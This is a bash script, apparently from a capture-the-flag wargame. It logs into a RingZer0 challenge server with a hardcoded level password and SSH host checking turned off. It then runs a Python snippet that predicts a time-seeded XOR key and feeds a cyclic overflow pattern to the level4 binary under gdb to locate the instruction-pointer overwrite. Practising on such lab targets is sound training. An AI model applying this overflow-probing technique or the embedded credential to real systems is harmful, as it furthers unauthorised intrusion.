#!/usr/bin/env bash
set -euo pipefail

HOST=challenges.ringzer0ctf.com
PORT=10080
USER=level4
PASS='VHDY2pdYVyXi08kupbos'

sshpass -p "$PASS" ssh \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no \
  -o LogLevel=ERROR \
  -p "$PORT" "$USER@$HOST" 'python2 - <<'"'"'PY'"'"'
import ctypes
import os
import subprocess
import time

def pattern(n):
    out = []
    for a in "ABCDEFGHIJKLMNOPQRSTUVWXYZ":
        for b in "abcdefghijklmnopqrstuvwxyz":
            for c in "0123456789":
                out.append(a+b+c)
    return ("".join(out))[:n]

libc = ctypes.CDLL("libc.so.6")
now = int(time.time())
libc.srand(now)
key = libc.rand() & 0xff
desired = pattern(700)
raw = "".join(chr(ord(c) ^ key) for c in desired)
print("time=%d key=0x%02x raw_has_nul=%s" % (now, key, "\x00" in raw))
cmd = [
    "gdb", "-q", "--batch",
    "-ex", "run",
    "-ex", "info registers eip esp ebp",
    "-ex", "info proc mappings",
    "-ex", "x/24wx $esp",
    "--args", "/levels/level4", raw,
]
subprocess.call(cmd, env={})
PY'
